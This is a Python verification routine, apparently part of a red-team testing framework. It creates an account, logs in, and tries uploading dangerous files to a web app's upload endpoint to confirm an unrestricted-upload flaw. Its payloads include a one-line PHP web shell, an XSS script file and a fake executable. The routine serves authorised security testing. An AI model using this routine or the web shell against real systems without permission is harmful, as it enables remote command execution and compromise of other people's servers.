import secrets

from redteam.transport.client import TransportClient


def verify_unrestricted_file_upload(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms unrestricted file upload only when a file with a dangerous
    extension (not an allowed data format) is accepted with a success
    status — never on a rejection (400/415/403), which would mean the
    extension allowlist is actually enforced.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"upload_{suffix}@example.com"
    password = "Password12345"

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    token = login.json()["authentication"]["token"]

    dangerous_files = {
        "exe": ("evil.exe", b"MZ fake executable content", "application/octet-stream"),
        "html": ("xss.html", b"<script>alert(1)</script>", "text/html"),
        "php": ("shell.php", b"<?php system($_GET['cmd']); ?>", "application/x-php"),
    }

    results = {}
    for name, (filename, content, mime) in dangerous_files.items():
        resp = client.request(
            "POST", f"{base_url}/file-upload",
            files={"file": (filename, content, mime)},
            headers={"Authorization": f"Bearer {token}"},
        )
        accepted = resp.status_code in (200, 201, 204)
        results[name] = {
            "filename": filename,
            "status_code": resp.status_code,
            "accepted": accepted,
            "body_preview": resp.text[:200],
        }

    client.close()
    any_accepted = any(r["accepted"] for r in results.values())
    return {"confirmed": any_accepted, "results": results}
